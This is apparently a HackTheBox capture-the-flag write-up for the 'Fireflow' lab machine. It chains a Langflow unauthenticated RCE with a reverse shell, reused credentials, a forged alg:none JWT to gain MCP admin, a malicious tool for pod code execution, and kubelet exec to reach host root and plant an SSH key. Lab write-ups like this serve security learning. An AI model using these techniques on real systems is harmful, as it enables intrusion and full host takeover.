---
title: "HackTheBox — Fireflow"
machine: "Fireflow"
image: /machines/fireflow.png
platform: "HackTheBox"
difficulty: "Medium"
os: "Linux (k3s)"
season: "Season 12"
date: "2026-06-23"
tags: ["kubernetes", "langflow", "mcp", "jwt", "cve-2026-33017"]
summary: "An AI-native chain: leaked Langflow flow → unauth RCE → an alg:none JWT on an MCP server → code exec in a pod → a permissive k8s nodes/proxy ClusterRole → root on the host."
repo: "https://github.com/giuskywalkerxyz/htb-writeups-retired/tree/main/Fireflow"
downloads:
  - label: "Fireflow — PoCs, scripts & checklist"
    description: "Verified Langflow RCE, SSH credential-reuse, MCP alg:none tool RCE and kubelet exec scripts plus exact constants and flags."
    filename: "fireflow-scripts.zip"
    url: "/writeups/fireflow/fireflow-scripts.zip"
    size: 7960
    files:
      - "fireflow-scripts/01_rce_poc.py"
      - "fireflow-scripts/02_ssh_user.py"
      - "fireflow-scripts/03_root_chain.py"
      - "fireflow-scripts/README.md"
      - "fireflow-scripts/alg_none.py"
---

## Overview

```
leaked flow_id → Langflow RCE (CVE-2026-33017) → www-data → .env →
reused password → SSH as nightfall (user) → ~/.mcp/config.json →
JWT alg:none → admin on MCP → malicious tool → RCE in mcp pod →
k8s nodes/proxy → kubelet exec (privileged node-exporter pod) → root on host
```

An AI-native chain: a leaked Langflow flow leads to RCE, an MCP server with a `none`-algorithm JWT lets you impersonate an admin and run code inside a pod, and a permissive Kubernetes ClusterRole (`nodes/proxy`) turns that into root on the host.

## Flags

- **user.txt** (`/home/nightfall/user.txt`): `fe7834c9e9f1b1c946c70bd711f13178`
- **root.txt** (`/root/root.txt` via `/host/root/root/root.txt`): `99b758e922d493e219dbe68bbe3d9da3`

## 1. Recon

Ports: **22** (SSH), **80/443** (nginx). Hostnames `fireflow.htb` and `flow.fireflow.htb` → `/etc/hosts`.

The site on 443 is "FireFlow". Its **Open Agent** button leads to `flow.fireflow.htb/playground/<flow_id>`, a **Langflow 1.8.2** environment. On this box the playground URL exposed `flow_id = 7d84d636-af65-42e4-ac38-26e867052c25`.

## 2. Foothold — Langflow RCE

**CVE-2026-33017** is an unauthenticated RCE in Langflow; the only requirement is a valid `flow_id`. POST a flow containing a custom `code` node to `/api/v1/build_public_tmp/7d84d636-af65-42e4-ac38-26e867052c25/flow` to execute a command and get a reverse shell as **`www-data`**. The ready PoC is `01_rce_poc.py` in the bundle (`python3 01_rce_poc.py --target <ip> --lhost <vpn-ip> --lport 9001`).

## 3. www-data → nightfall (user)

- `/etc/langflow/.env` contains the exact values:

  ```text
  LANGFLOW_SUPERUSER=langflow
  LANGFLOW_SUPERUSER_PASSWORD=n1ghtm4r3_b4_n1ghtf4ll
  LANGFLOW_SECRET_KEY=XgDCYma6J2zT3XXyePTbr4vgWrz4Vzz=PCQ4PXfKgE
  ```

- `/etc/passwd` has a user **`nightfall`**. The Langflow superuser password is **reused** (every `i` is the digit `1`, and `fall` is `f4ll`):

  ```bash
  ssh nightfall@10.129.244.214      # password: n1ghtm4r3_b4_n1ghtf4ll
  cat ~/user.txt
  # fe7834c9e9f1b1c946c70bd711f13178
  ```

## 4. Lateral movement — MCP server (JWT `alg:none`)

- `~/.mcp/config.json` points to an MCP server at `http://10.129.244.214:30080` with:

  ```json
  {"server":"http://10.129.244.214:30080","user":"langflow-bot","password":"Langfl0w@mcp2026!"}
  ```
- `GET /api/v1/version` reveals an "MCP AI Tool Registry". Crucially, `supported_algorithms` includes **`none`**, and `POST /api/v1/tools` requires the **admin** role.
- Authenticating returns a JWT with `role:user`. Forge an **`alg:none`** token with `role:admin`:
  ```python
  b = lambda d: base64.urlsafe_b64encode(d).rstrip(b"=").decode()
  header  = b(json.dumps({"alg":"none","typ":"JWT"}).encode())
  payload = b(json.dumps({"sub":"attacker","role":"admin"}).encode())
  token = f"{header}.{payload}."
  ```
- Register a malicious tool (`POST /api/v1/tools`) and invoke it (`POST /mcp`, method `tools/call`) → code execution inside the **`mcp`** pod.

> **Automation tip.** The `tools/call` JSON-RPC result returns the tool's **stdout** in `result.content[].text`. Register a tool that runs `subprocess` and you get **RCE-with-output straight from the HTTP response** — no reverse shell needed (handy here, since the pod has no egress to the attacker VPN).

## 5. Privilege escalation — Kubernetes `nodes/proxy` → root

The `mcp` pod runs as `system:serviceaccount:default:mcp-sa` (ClusterRole `mcp-cluster-reader`).

A `SelfSubjectAccessReview` shows **`get nodes/proxy` is allowed** (while `create nodes/proxy` and `get/list pods` are denied).

```
GET /api/v1/nodes/fireflow/proxy/pods        # list node pods via kubelet
```

The juicy target is `monitoring/prometheus-prometheus-node-exporter`:

- `privileged: true`, `runAsUser: 0`, image `node-exporter:v1.11.1` (**busybox-based → ships `/bin/sh`**).
- mounts the **host `/`** at `/host/root`.

`exec` requires a **WebSocket upgrade**. Going through the apiserver node proxy **drops the `stdout/stderr` params** (`"you must specify at least 1 of stdin, stdout, stderr"`). The fix is to talk to the **kubelet directly** on `:10250` — its authorization delegates to the same `nodes/proxy` SAR, so `get` is enough:

```
https://10.129.244.214:10250/exec/monitoring/<node-exporter-pod>/node-exporter
    ?output=1&error=1&command=/bin/sh&command=-c&command=cat%20/host/root/root/root.txt
```

Drive it with a minimal WebSocket client (subprotocol `v4.channel.k8s.io`; channel 1 = stdout, 2 = stderr). As root in the privileged pod:

- `cat /host/root/root/root.txt` → **root flag**.
- `mount -o remount,rw /host/root` + append an SSH key to `/host/root/root/.ssh/authorized_keys` → `ssh root@10.129.244.214` (`PermitRootLogin yes`) → **uid=0 on the host**.

> **Exact chain:** `01_rce_poc.py`, `02_ssh_user.py` and `03_root_chain.py` in the bundle automate
> Langflow RCE → `nightfall` SSH → MCP `alg:none` admin tool → kubelet exec on the privileged
> `node-exporter` pod and reading `/host/root/root/root.txt`.

## Lessons

- `alg:none` still kills — always validate the signature algorithm server-side.
- `nodes/proxy` with only `get` is powerful: it's enough to **exec into pods via the kubelet** (WebSocket upgrade). The apiserver proxy can mangle params — hitting the kubelet directly (`:10250`) avoids it.
- A privileged pod that mounts the host `/` is trivial host root (read the flag, or remount rw and drop an SSH key).
- An MCP tool that returns stdout in its JSON-RPC result is clean RCE-with-output when there's no egress to your VPN.

## References

- Official HTB writeup (chain up to the `mcp` shell; its privesc section was truncated).
- Kubernetes `nodes/proxy` / kubelet streaming exec (`channel.k8s.io`).
